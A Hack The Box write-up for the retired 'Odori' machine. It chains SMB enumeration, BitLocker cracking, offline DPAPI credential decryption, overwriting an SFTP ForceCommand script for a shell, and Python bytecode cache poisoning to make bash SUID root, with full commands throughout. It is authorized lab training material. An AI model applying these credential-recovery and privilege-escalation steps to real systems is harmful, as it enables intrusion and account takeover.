---
title: "Hack The Box — Odori"
summary: "Odori chains SMB discovery, BitLocker and DPAPI credential recovery, an SFTP login restriction bypass, and Python bytecode tampering to gain root."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-22
publishedAt: 2026-12-22T23:40:00+02:00
tags:
  - smb
  - bitlocker
  - dpapi
  - credential-recovery
  - sftp
  - python-bytecode
  - privilege-escalation
tools:
  - Nmap
  - smbclient
  - John the Ripper
  - qemu-nbd
  - libbde
  - pypykatz
  - Impacket
  - SFTP
  - SSH
cves: []
htbUrl: "https://app.hackthebox.com/machines/Odori"
cover: "/images/writeups/hackthebox/machines/odori/cover.png"
coverAlt: "Odori machine artwork showing a maid holding a Windows laptop inside an orange ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [Odori appears in HTB's Retired Machines list](https://app.hackthebox.com/machines?tab=retired). Flags, personal data, and unrelated secrets are omitted. The lab-only BitLocker password and account credential are shown only where needed to reproduce the attack path.

## Executive summary

Odori exposes SSH and a Samba `backup` share. The share points to a separate VMDK download containing a BitLocker-encrypted Windows volume. Cracking the BitLocker password and mounting the volume reveals Windows registry hives and a Task Scheduler credential protected with DPAPI. Offline decryption recovers the `svc_backup` password for the Linux target. Although SSH forces this account into SFTP, the account can replace the script used by `ForceCommand`, turning the next login into a shell. A root-run archiver then imports a Python helper whose cache directory is writable by other users. Replacing the same-length `tar` path inside its `.pyc` file makes the archiver run our script and set the SUID bit on Bash.

## Target information

| Item | Value |
| --- | --- |
| Target | Odori |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Lab attachment | `odori.7z` containing `file02.vmdk` |
| Main path | SMB hint → BitLocker VMDK → DPAPI credential → SFTP script overwrite → Python cache poisoning → root |

Start a retired Odori instance and connect Kali to the HTB VPN. Use the IP shown in your own machine session:

```bash
TARGET="YOUR_ODORI_IP"
mkdir -p ~/Documents/HackTheBox/Odori
cd ~/Documents/HackTheBox/Odori
```

The VMDK is **not** an Odori virtual machine to boot locally. It is an offline Windows disk image supplied as part of the lab. Keep enough free space for the 18 GB archive, its extracted 20 GB disk, and any local copies you make.

## Enumeration

### Scan TCP services

The full TCP scan showed SSH and Samba:

```bash
nmap "$TARGET" -T3 -sVC -p-
```

```text
22/tcp  open  ssh         OpenSSH 8.9p1 Ubuntu
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
```

Our earlier `-T5` scan hit Nmap's retransmission cap. A gentler timing setting is a good choice if your VPN path is unreliable. TCP/139 and TCP/445 are two ways to reach SMB; the share list is more useful here than the generic `smbd 4` banner.

### Enumerate anonymous SMB access

```bash
smbclient -L "//$TARGET" -U '%' -N
smbclient "//$TARGET/backup" -U '%' -N -c 'ls'
```

```text
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
backup          Disk      Server Backups
IPC$            IPC       IPC Service

  info.txt                            N       66
```

Download the small hint:

```bash
smbclient "//$TARGET/backup" -U '%' -N -c 'get info.txt backup-info.txt'
cat backup-info.txt
```

```text
Please download the .vmdk file linked in the machine description.
```

An SMB1 workgroup-listing error after `smbclient -L` does not invalidate this result: SMB2/3 negotiation and anonymous access to `backup` already worked. We did not find the large disk in the share; the hint directs us to the machine's separate download.

## Initial access

### Extract and identify the disk image

Download `odori.7z` from the [Odori machine page](https://app.hackthebox.com/machines/Odori) and place it in the working directory. Extract the archive using the password displayed by HTB, if prompted:

```bash
7z x odori.7z
file file02.vmdk
```

```text
file02.vmdk: VMware4 disk image
```

The 20 GB VMDK is a disk artifact, not the Linux target. Its Windows volume is protected with BitLocker, so first recover the volume password from its metadata.

### Recover the BitLocker password

`bitlocker2john` extracts attackable BitLocker metadata, and John tests candidates from a wordlist:

```bash
bitlocker2john -i file02.vmdk > bitlocker.hash
john --format=bitlocker --wordlist=/usr/share/wordlists/rockyou.txt bitlocker.hash
john --show --format=bitlocker bitlocker.hash
```

The lab's password is `123456789`. The extractor may report both a recovery-password and a user-password VMK; the useful finding is the password that successfully unlocks the volume. If `rockyou.txt` is still compressed on your Kali installation, unpack it into your working directory and point `--wordlist` there.

### Expose the BitLocker partition read-only

Use QEMU's network block device driver to inspect the VMDK without modifying it:

```bash
sudo modprobe nbd max_part=8
sudo qemu-nbd --read-only --format=vmdk --connect=/dev/nbd0 file02.vmdk
lsblk -o NAME,SIZE,FSTYPE,PARTLABEL /dev/nbd0
```

```text
nbd0       20G
├─nbd0p1  100M
├─nbd0p2   16M
├─nbd0p3 19.4G
└─nbd0p4  524M
```

Partition `/dev/nbd0p3` has the `-FVE-FS-` BitLocker signature. In this run, `dislocker` initially exposed a `dislocker-file`, but the FUSE endpoint disconnected and `ntfs-3g` could not read `$UpCase`. That error alone did not establish that the NTFS filesystem was damaged. `libbde` successfully decrypted the same partition:

```bash
sudo apt install libbde-utils ntfs-3g
sudo mkdir -p /mnt/odori-bde /mnt/odori-windows
sudo bdemount -p 123456789 /dev/nbd0p3 /mnt/odori-bde
sudo file -s /mnt/odori-bde/bde1
sudo mount -t ntfs-3g -o loop,ro /mnt/odori-bde/bde1 /mnt/odori-windows
sudo ls /mnt/odori-windows
```

`file` should identify `bde1` as NTFS; the mounted volume contains `Config`, `Data`, `Scripts`, `Users`, and `Windows`. Keep both the VMDK and decrypted filesystem read-only during analysis.

### Find the backup account

The mounted volume contains `Scripts/backup.ps1`:

```bash
sudo sed -n '1,100p' /mnt/odori-windows/Scripts/backup.ps1
```

The script names `odori.vl`, `svc_backup`, the SMB share, and a commented SFTP backup routine. The password in that routine is masked, so we need another source. A Windows scheduled task credential is stored as a DPAPI-protected blob under the SYSTEM profile. Offline DPAPI decryption requires the registry hives and the matching masterkey file.

### Recover the DPAPI masterkey

Copy the `SYSTEM` and `SECURITY` hives to a local working directory, then inspect the candidate credential blob to obtain its masterkey GUID:

```bash
mkdir -p registry
sudo cp /mnt/odori-windows/Windows/System32/config/{SYSTEM,SECURITY} registry/
sudo chown "$(id -u):$(id -g)" registry/{SYSTEM,SECURITY}

CRED_DIR=/mnt/odori-windows/Windows/System32/config/systemprofile/AppData/Local/Microsoft/Credentials
impacket-dpapi credential -file "$CRED_DIR/FB28D44A1080F4C10BF3530DD6D7B9E1"
```

The output identifies `Guid MasterKey: BB3025A7-E7D7-405E-BB83-13113F771DEB` and says it cannot decrypt without a key. Its matching file is under the system account's `Protect/S-1-5-18/User` directory. Impacket can derive the DPAPI_SYSTEM material from the offline hives and decrypt that masterkey:

```bash
impacket-dpapi masterkey \
  -file /mnt/odori-windows/Windows/System32/Microsoft/Protect/S-1-5-18/User/bb3025a7-e7d7-405e-bb83-13113f771deb \
  -system registry/SYSTEM \
  -security registry/SECURITY
```

Copy the **Decrypted key** hex string from your output. Use it for the credential blob; do not copy the registry boot key, LSA key, or the shorter DPAPI_SYSTEM user key by mistake:

```bash
MASTERKEY='0xPASTE_DECRYPTED_MASTERKEY_HEX_HERE'
impacket-dpapi credential \
  -file "$CRED_DIR/FB28D44A1080F4C10BF3530DD6D7B9E1" \
  -key "$MASTERKEY"
```

The decrypted entry is a Task Scheduler credential for `FILE02\svc_backup`. In this lab, the password appears in the second `Unknown` field as `Napping2Curator`. This credential belongs to the retired lab machine; it is unrelated to the author's personal accounts.

### Turn SFTP access into a shell

Use the recovered password to log in through SFTP:

```bash
sftp "svc_backup@$TARGET"
```

From the SFTP prompt, inspect the login restriction and the file it executes:

```text
sftp> get /etc/ssh/sshd_config sshd_config.odori
sftp> get /opt/restrict restrict.original
sftp> ls -l /opt/restrict
sftp> bye
```

```bash
grep -A4 'Match group svc_backup' sshd_config.odori
cat restrict.original
```

```text
Match group svc_backup
       #ChrootDirectory /backup
       ForceCommand /opt/restrict /home/%u
       AllowTcpForwarding no

#!/bin/bash
/usr/lib/openssh/sftp-server -d $1
```

`ForceCommand` invokes `/opt/restrict` on login, but that file is writable by `svc_backup`. SFTP can therefore replace the very script that enforces SFTP-only access. The commented `ChrootDirectory` is significant: the account can reach `/opt/restrict` through the SFTP server.

Create a replacement on Kali and upload it over SFTP:

```bash
printf '#!/bin/bash\nexec /bin/bash -i\n' > restrict.shell
sftp "svc_backup@$TARGET"
```

```text
sftp> put restrict.shell /opt/restrict
sftp> ls -l /opt/restrict
sftp> bye
```

The replacement retains the original executable permissions. Start a new SSH session:

```bash
ssh -tt "svc_backup@$TARGET"
```

```sh
id
ls ~
cat ~/user.txt
```

The shell runs as `uid=1001(svc_backup)` and `user.txt` is present. Submit the flag to HTB; keep its value out of a public write-up.

## Privilege escalation

### Inspect the archiver and its cache permissions

The local archiver scans `/backup` and moves files older than three years into `/archive`. Inspect its source, helper, and cache directory:

```sh
ls -ld /backup /archive /opt/archiver /opt/archiver/__pycache__
ls -la /opt/archiver/__pycache__
cat /opt/archiver/app.py
cat /opt/archiver/helper.py
```

Relevant lines from the source:

```python
# app.py
from helper import tar_and_move_files
backup_dir = '/backup'
archive_dir = '/archive'
threshold_date = datetime.now() - timedelta(days=3*365)

# helper.py
subprocess.Popen(["/usr/bin/tar", "-czf", tar_filename,
                  "-C", os.path.dirname(file_path), os.path.basename(file_path)])
os.remove(file_path)
```

The source files and `/opt/archiver` are owned by root, but `/opt/archiver/__pycache__` is mode `757` (`drwxr-xrwx`). Everyone can create and replace entries there, even though `helper.cpython-310.pyc` itself is root-owned. The archiver runs periodically with root privileges, as confirmed in this run by the disappearance of a staged old file and the subsequent SUID change. The precise scheduler configuration was not needed for this path.

### Replace the command path in cached bytecode

Back up the original cache file in the lab session. The byte string `/usr/bin/tar` is present in the compiled code. Its replacement `/tmp/bin/tar` has the **same byte length**, so an in-place string substitution does not shift other serialized bytecode fields:

```sh
cp /opt/archiver/__pycache__/helper.cpython-310.pyc ~/helper.pyc.original
grep -aob '/usr/bin/tar' /opt/archiver/__pycache__/helper.cpython-310.pyc

mkdir -p /tmp/bin
printf '#!/bin/sh\nchmod u+s /bin/bash\n' > /tmp/bin/tar
chmod 755 /tmp/bin/tar

sed -i 's|/usr/bin/tar|/tmp/bin/tar|' \
  /opt/archiver/__pycache__/helper.cpython-310.pyc
grep -aob '/tmp/bin/tar' /opt/archiver/__pycache__/helper.cpython-310.pyc
```

In this run, `grep` found the original and replacement strings at byte offset `263`. `sed -i` can replace the root-owned cache file because the **directory** is writable: it writes a temporary file and renames it over the old entry. Python 3.10 then loads the poisoned `.pyc` while the source module remains unchanged. This depends on the cache passing Python's source freshness check, which it did in the lab.

### Trigger the archiver and obtain root

Create a file old enough to pass the archiver's three-year threshold. When the root-run archiver handles it, the poisoned helper invokes `/tmp/bin/tar` instead of `/usr/bin/tar`:

```sh
touch -d '2015-08-09 13:38:36 UTC' /backup/ancient
ls -l /bin/bash
```

Wait for the next archiver cycle and check again:

```sh
ls -l /bin/bash
ls -l /backup/ancient
```

The observed Bash mode changed from `-rwxr-xr-x` to `-rwsr-xr-x`, and `/backup/ancient` disappeared. The test for `/bin/bash` **must** show the `s` before the next step; running `bash -p` early will still leave you as `svc_backup`.

```sh
/bin/bash -p
id
cat /root/root.txt
```

`bash -p` preserves the effective UID from the SUID binary, yielding a root shell. Submit the root flag to HTB without publishing its value.

## What did not work

- The first `smbclient -L` run ended with an SMB1 workgroup-negotiation error. SMB2/3 and the anonymous `backup` share were functional; the error applied only to the optional legacy workgroup listing.
- Trying a literal `SHARE_NAME` path returned `NT_STATUS_BAD_NETWORK_NAME`. The actual share was `backup`.
- The first `dislocker-file` mount failed with an NTFS `$UpCase` read error after the FUSE endpoint disconnected. Mounting the same BitLocker partition with `libbde` succeeded.
- Running `/bin/bash -p` before the archiver executed the replacement command did not elevate privileges. The SUID bit appeared after the periodic job processed the old file.

## Attack path

1. Enumerate SMB and read the anonymous `backup` hint.
2. Download `odori.7z`, extract `file02.vmdk`, recover the BitLocker password, and mount the NTFS volume read-only.
3. Use the offline registry hives and DPAPI masterkey to decrypt the stored `svc_backup` Task Scheduler credential.
4. Log in with SFTP, replace the writable SSH `ForceCommand` script, and reconnect for a shell as `svc_backup`.
5. Replace the `tar` path inside the writable Python cache entry, stage an old file in `/backup`, and let the root-run archiver execute the replacement.
6. Use the resulting SUID Bash binary with `bash -p` to obtain root.

## Lessons learned

- BitLocker protects an offline volume until its unlocking secret is recovered; DPAPI separately protects stored credentials through Windows system and user key material. Unlocking the disk alone does not reveal the Task Scheduler password.
- A forced SFTP command is only as strong as the file permissions and filesystem isolation around the command it executes. Here, `svc_backup` could replace that command itself.
- A privileged Python process must not import bytecode from a directory writable by untrusted users. Directory permissions can let an attacker replace a root-owned `.pyc` file even when the file mode looks safe.
- Check the observed state after each step: a readable NTFS mount, the matching DPAPI masterkey, a real user shell, and finally the SUID bit on Bash. These observations distinguish a successful chain from a plausible command sequence.
- Defenders should restrict write access to forced-command scripts and privileged Python code/cache paths, validate backup job inputs, and monitor unexpected SUID permission changes.

## References

- [Hack The Box: Odori machine](https://app.hackthebox.com/machines/Odori)
- [Microsoft: BitLocker overview](https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/)
- [Microsoft: Data Protection API](https://learn.microsoft.com/en-us/windows/win32/seccng/cng-dpapi)
- [OpenSSH `sshd_config`: ForceCommand](https://man.openbsd.org/sshd_config#ForceCommand)
- [Python: Cached bytecode invalidation](https://docs.python.org/3/library/py_compile.html#py_compile.PycInvalidationMode)
- [GNU Bash Reference Manual: privileged mode (`-p`)](https://www.gnu.org/software/bash/manual/bash.pdf#page=100)
